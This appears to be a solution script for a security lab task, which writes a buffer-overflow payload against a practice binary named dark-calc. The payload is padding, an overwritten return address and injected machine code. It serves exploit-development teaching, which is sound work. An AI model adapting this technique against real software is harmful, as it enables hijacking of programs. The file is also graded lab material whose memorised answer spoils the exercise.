#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b'AAAAAAAAAAAAAAAABBBBBBBB\x0b\x1e\x40\x00\x00\x00\x00\x00\x6a\x04\x5f\xb8\x87\x1a\x40\x00\x68\x80\x18\x40\x00\xff\xe0\n'

sys.stdout.buffer.write(payload)
